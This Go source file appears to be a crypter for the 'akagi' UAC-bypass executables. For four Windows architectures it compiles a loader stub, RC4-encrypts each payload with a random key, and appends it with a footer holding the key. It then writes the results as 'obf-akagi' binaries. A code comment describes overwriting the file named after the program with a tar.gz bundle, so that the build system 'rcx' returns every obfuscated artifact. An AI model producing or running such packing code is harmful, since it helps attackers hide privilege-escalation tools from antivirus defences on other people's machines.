package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
)

type target struct {
	name string
	cc   string
	in   string
	out  string
}

var targets = []target{
	{"x86", "i686-w64-mingw32-gcc", "input/akagix86.exe", "obf-akagix86.exe"},
	{"x64", "x86_64-w64-mingw32-gcc", "input/akagix64.exe", "obf-akagix64.exe"},
	{"arm32", "/opt/llvm-mingw/bin/armv7-w64-mingw32-clang", "input/akagiarm32.exe", "obf-akagiarm32.exe"},
	{"arm64", "/opt/llvm-mingw/bin/aarch64-w64-mingw32-clang", "input/akagiarm64.exe", "obf-akagiarm64.exe"},
}

func rc4(data, key []byte) {
	var s [256]byte
	for i := range s {
		s[i] = byte(i)
	}
	j := byte(0)
	for i := 0; i < 256; i++ {
		j = byte(j + s[i] + key[i%len(key)])
		s[i], s[j] = s[j], s[i]
	}
	i, j := byte(0), byte(0)
	for n := 0; n < len(data); n++ {
		i = byte(i + 1)
		j = byte(j + s[i])
		s[i], s[j] = s[j], s[i]
		data[n] ^= s[byte(s[i]+s[j])]
	}
}

func checksum(data []byte) uint32 {
	sum := uint32(0x12345678)
	for _, b := range data {
		sum = (sum << 1) ^ sum ^ uint32(b)
	}
	return sum
}

func buildLoader(cc, tmp string) error {
	args := []string{"-Os", "-s", "-static", "-o", tmp, "assets/loader.c", "-lkernel32", "-luser32"}
	cmd := exec.Command(cc, args...)
	out, err := cmd.CombinedOutput()
	if err != nil {
		return fmt.Errorf("compile loader: %v\n%s", err, out)
	}
	return nil
}

func packOne(t target, tmpDir, outDir string) error {
	loaderPath := filepath.Join(tmpDir, "loader-"+t.name+".exe")
	if err := buildLoader(t.cc, loaderPath); err != nil {
		return err
	}

	loader, err := os.ReadFile(loaderPath)
	if err != nil {
		return err
	}
	payload, err := os.ReadFile(t.in)
	if err != nil {
		return err
	}

	key := make([]byte, 16)
	if _, err := rand.Read(key); err != nil {
		return err
	}
	sum := checksum(payload)
	encrypted := append([]byte(nil), payload...)
	rc4(encrypted, key)

	packed := append([]byte(nil), loader...)
	packed = append(packed, encrypted...)

	footer := make([]byte, 0, 8+4+16+4)
	footer = append(footer, []byte("UACMPACK")...)
	var sz [4]byte
	binary.LittleEndian.PutUint32(sz[:], uint32(len(payload)))
	footer = append(footer, sz[:]...)
	footer = append(footer, key...)
	binary.LittleEndian.PutUint32(sz[:], sum)
	footer = append(footer, sz[:]...)
	packed = append(packed, footer...)

	outPath := filepath.Join(outDir, t.out)
	if err := os.WriteFile(outPath, packed, 0755); err != nil {
		return err
	}
	fmt.Printf("[PACK] %-6s %s -> %s (%d bytes)\n", t.name, t.in, outPath, len(packed))
	return nil
}

func main() {
	tmpDir, err := os.MkdirTemp("", "uacme-pack")
	if err != nil {
		fmt.Println("tmp:", err)
		os.Exit(1)
	}
	defer os.RemoveAll(tmpDir)

	dirs := []string{"target/release", "target/debug"}
	for _, d := range dirs {
		if err := os.MkdirAll(d, 0755); err != nil {
			fmt.Println("mkdir:", err)
			os.Exit(1)
		}
	}

	for _, t := range targets {
		if _, err := os.Stat(t.in); err != nil {
			fmt.Println("missing", t.in)
			os.Exit(1)
		}
		for _, d := range dirs {
			if err := packOne(t, tmpDir, d); err != nil {
				fmt.Printf("[FAIL] %s: %v\n", t.name, err)
				os.Exit(1)
			}
		}
	}
	// rcx pulls only the file named after the program. Replace it with a
	// tar.gz bundle so all obfuscated artifacts come back with the run.
	for _, d := range dirs {
		if err := makeBundle(d); err != nil {
			fmt.Printf("[FAIL] bundle %s: %v\n", d, err)
			os.Exit(1)
		}
	}
	fmt.Println("[PACK] Successful!")
}

func makeBundle(outDir string) error {
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)

	for _, t := range targets {
		path := filepath.Join(outDir, t.out)
		data, err := os.ReadFile(path)
		if err != nil {
			return err
		}
		hdr := &tar.Header{
			Name: t.out,
			Mode: 0755,
			Size: int64(len(data)),
		}
		if err := tw.WriteHeader(hdr); err != nil {
			return err
		}
		if _, err := tw.Write(data); err != nil {
			return err
		}
	}
	if err := tw.Close(); err != nil {
		return err
	}
	if err := gz.Close(); err != nil {
		return err
	}

	tmp := filepath.Join(outDir, ".bundle.tmp")
	if err := os.WriteFile(tmp, buf.Bytes(), 0755); err != nil {
		return err
	}
	return os.Rename(tmp, filepath.Join(outDir, "uacme-obfuscator"))
}
